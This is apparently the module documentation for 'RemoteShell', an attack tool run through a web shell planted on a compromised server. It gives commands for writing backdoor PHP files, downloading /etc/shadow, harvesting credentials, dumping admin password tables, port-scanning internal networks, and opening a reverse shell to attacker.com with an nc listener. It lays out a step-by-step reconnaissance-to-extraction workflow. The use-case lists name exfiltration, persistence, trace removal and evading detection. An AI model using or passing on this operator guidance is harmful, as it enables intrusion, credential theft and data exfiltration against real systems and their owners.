# Operation Modules Documentation

## Overview

RemoteShell includes 6 powerful operation modules that extend functionality beyond basic command execution. Modules are accessed with the `:` prefix in interactive mode.

## Module System

### Loading Modules

Modules are automatically loaded when RemoteShell starts. You'll see:

```
[*] Type ':help' to see available modules and commands
```

### Listing Available Modules

```bash
[remote] $ :help
```

## File Operations Module

Comprehensive file system operations.

### Commands

#### :cat - Read File

```bash
:cat /path/to/file
:cat /etc/passwd
:cat /var/www/html/config.php
```

**Returns**: File contents

#### :write - Write File

```bash
:write /path/to/file "content"
:write /tmp/test.txt "Hello World"
:write /var/www/backdoor.php "<?php echo 'test'; ?>"
```

**Returns**: Success/failure message

#### :rm - Delete File

```bash
:rm /path/to/file
:rm /tmp/test.txt
:rm /var/www/old_shell.php
```

**Returns**: Success/failure message

#### :ls - List Directory

```bash
:ls /path/to/directory
:ls /var/www/html
:ls /home
:ls .
```

**Returns**: Directory listing with permissions, owner, size

#### :find - Search Files

```bash
:find /path --name "pattern"
:find /var/www --name "*.php"
:find /home --name "config*"
:find / --name "passwd"
```

**Options**:
- `--name PATTERN` - File name pattern
- Path can be any directory

**Returns**: List of matching files

#### :grep - Search File Contents

```bash
:grep "pattern" /path/to/files
:grep "password" /var/www/*.php
:grep "admin" /etc --recursive
:grep "mysql" /var/www/config.php
```

**Options**:
- `--recursive` - Search subdirectories

**Returns**: Matching lines with file names

#### :download - Get File (Base64)

```bash
:download /path/to/file
:download /etc/passwd
:download /var/www/database.sqlite
```

**Returns**: Base64-encoded file content (decode locally)

**Example**:
```bash
# In RemoteShell
:download /etc/passwd

# Locally, decode the output
echo "BASE64STRING" | base64 -d > passwd.txt
```

### Use Cases

- **Reconnaissance**: List files, search for configs
- **Data Exfiltration**: Download sensitive files
- **Persistence**: Write backdoor files
- **Cleanup**: Remove traces

## System Operations Module

System information and process management.

### Commands

#### :sysinfo - System Information

```bash
:sysinfo
```

**Returns**:
- Operating system
- Kernel version
- Hostname
- CPU information
- Memory information
- Disk usage

#### :ps - Process List

```bash
:ps
:ps --detail
```

**Options**:
- `--detail` - Show full process details

**Returns**: Running processes with PID, user, command

#### :env - Environment Variables

```bash
:env
:env VARIABLE_NAME
:env PATH
:env HOME
```

**Returns**: All environment variables or specific variable value

#### :services - List Services

```bash
:services
```

**Returns**: Running system services (systemd, init.d, etc.)

#### :whoami - Current User

```bash
:whoami
```

**Returns**: Current user name

#### :hostname - System Hostname

```bash
:hostname
```

**Returns**: System hostname

### Use Cases

- **Enumeration**: Gather system information
- **Privilege Check**: Identify current user and permissions
- **Service Discovery**: Find running services
- **Resource Assessment**: Check disk space and memory

## Network Operations Module

Network reconnaissance and connectivity.

### Commands

#### :portscan - Port Scanning

```bash
:portscan host port_range
:portscan 192.168.1.1 1-1000
:portscan target.com 80,443,8080,3306
:portscan localhost 20-30
```

**Format**:
- Single port: `80`
- Port range: `1-1000`
- Multiple ports: `80,443,8080`

**Returns**: Open ports

#### :ifconfig - Network Interfaces

```bash
:ifconfig
```

**Returns**: Network interfaces with IP addresses, MAC addresses

#### :curl - HTTP Request

```bash
:curl <url>
:curl https://example.com
:curl https://api.example.com/data
:curl http://internal-service:8080/status
```

**Options**:
- `--method METHOD` - HTTP method (GET, POST, etc.)
- `--data DATA` - Request body
- `--header HEADER` - Custom header

**Returns**: HTTP response

**Example**:
```bash
:curl https://api.github.com/users/octocat --method GET
```

#### :revshell - Initiate Reverse Shell

```bash
:revshell <host> <port>
:revshell attacker.com 4444
:revshell 192.168.1.100 9001
```

**Pre-requisite**: Listener on attacker machine
```bash
nc -lvnp 4444
```

**Returns**: Connection attempt status

#### :netstat - Network Connections

```bash
:netstat
```

**Returns**: Active network connections

### Use Cases

- **Network Mapping**: Discover open ports and services
- **Lateral Movement**: Scan internal networks
- **Data Exfiltration**: HTTP requests to external servers
- **Reverse Shells**: Establish alternative connections

## SQL Operations Module

Database connectivity and queries.

### Commands

#### :mysql - MySQL/MariaDB Connection

```bash
:mysql --host HOST --user USER --password PASS --database DB
:mysql --host localhost --user root --password secret --database webapp
:mysql --host 192.168.1.50 --user dbuser --password dbpass --database production
```

**Options**:
- `--host HOST` - Database server
- `--user USER` - Database user
- `--password PASS` - Database password
- `--database DB` - Database name
- `--port PORT` - Port (default: 3306)

**Returns**: Connection status

#### :pgsql - PostgreSQL Connection

```bash
:pgsql --host HOST --user USER --password PASS --database DB
:pgsql --host localhost --user postgres --password secret --database myapp
```

**Options**: Same as MySQL

**Returns**: Connection status

#### :query - Execute SQL Query

```bash
:query "SQL_STATEMENT"
:query "SELECT * FROM users"
:query "SHOW DATABASES"
:query "SELECT user, host FROM mysql.user"
:query "SELECT version()"
```

**Note**: Must connect with `:mysql` or `:pgsql` first

**Returns**: Query results in table format

### Example Session

```bash
# Connect to database
[remote] $ :mysql --host localhost --user root --password toor --database webapp

# List databases
[remote] $ :query "SHOW DATABASES"

# Select data
[remote] $ :query "SELECT * FROM users LIMIT 10"

# Get user information
[remote] $ :query "SELECT user, password FROM admin_users"
```

### Use Cases

- **Database Enumeration**: List databases and tables
- **Data Extraction**: Query sensitive information
- **Privilege Escalation**: Extract credentials
- **Persistence**: Create backdoor users

## Audit Operations Module

Security assessment and reconnaissance.

### Commands

#### :findsuid - Find SUID Files

```bash
:findsuid [path]
:findsuid /
:findsuid /usr/bin
:findsuid /usr/local
```

**Returns**: Files with SUID bit set (potential privilege escalation)

**Default path**: `/` (entire filesystem)

#### :findsgid - Find SGID Files

```bash
:findsgid [path]
:findsgid /
:findsgid /usr/bin
```

**Returns**: Files with SGID bit set

#### :phpinfo - PHP Configuration

```bash
:phpinfo
```

**Returns**: PHP configuration information (if available)

**Note**: Works with PHP shells only

#### :passwd - Read /etc/passwd

```bash
:passwd
```

**Returns**: Contents of /etc/passwd file

**Use**: User enumeration

#### :findconfig - Find Configuration Files

```bash
:findconfig [path]
:findconfig /var/www
:findconfig /etc
:findconfig /home
```

**Returns**: Common configuration files (config.php, settings.ini, .env, etc.)

**Search patterns**:
- `config.*`
- `settings.*`
- `.env`
- `*.conf`
- `database.*`

#### :findcreds - Search for Credentials

```bash
:findcreds [path]
:findcreds /var/www
:findcreds /home
:findcreds /opt
```

**Returns**: Files potentially containing credentials

**Search patterns**:
- `password`
- `passwd`
- `credential`
- `secret`
- `api_key`
- `private_key`

### Use Cases

- **Privilege Escalation**: Find SUID/SGID binaries
- **Credential Harvesting**: Locate passwords and keys
- **Configuration Analysis**: Discover sensitive settings
- **User Enumeration**: List system users

## Module Best Practices

### 1. Reconnaissance Order

```bash
# 1. System information
:sysinfo
:whoami
:hostname

# 2. Network enumeration
:ifconfig
:netstat

# 3. File system recon
:ls /var/www
:find /var/www --name "config*"

# 4. Credential search
:findcreds /var/www
:findconfig /etc

# 5. Privilege checks
:findsuid /
:passwd
```

### 2. Database Extraction

```bash
# Connect
:mysql --host localhost --user root --password pass --database app

# Enumerate
:query "SHOW DATABASES"
:query "SHOW TABLES"

# Extract
:query "SELECT * FROM users"
:query "SELECT * FROM admin"
```

### 3. File Operations

```bash
# Search for interesting files
:find /var/www --name "*.php"
:grep "password" /var/www/*.php

# Download specific files
:download /var/www/html/config.php
:download /etc/shadow
```

### 4. Network Operations

```bash
# Internal network scan
:portscan 192.168.1.1 1-1000

# Test outbound connectivity
:curl https://your-server.com/beacon

# Establish reverse shell
:revshell attacker.com 4444
```

## Error Handling

Modules gracefully handle errors:

```bash
[remote] $ :cat /nonexistent
[!] Error: File not found

[remote] $ :mysql --host invalid --user test --password test
[!] Error: Connection failed
```

## Module Output Format

Modules return formatted output:

- **Success**: Clean, structured data
- **Errors**: `[!] Error: message`
- **Tables**: Formatted tables for structured data
- **Lists**: Bulleted or numbered lists

## Performance Considerations

- **Large operations**: Some operations (`:find /`, `:findsuid /`) can be slow
- **Timeouts**: Increase timeout for large scans
- **Network delays**: Port scans and HTTP requests depend on network

## Security Notes

1. **Modules execute on target**: All operations run server-side
2. **Detection risk**: Some operations (port scans, SUID search) may trigger alerts
3. **Resource usage**: Large searches can consume server resources
4. **Logging**: Operations may be logged by the target system

## See Also

- [REMOTESHELL.md](REMOTESHELL.md) - Client usage
- [GENERATORS.md](GENERATORS.md) - Shell generation
- [SETUP.md](SETUP.md) - Installation guide
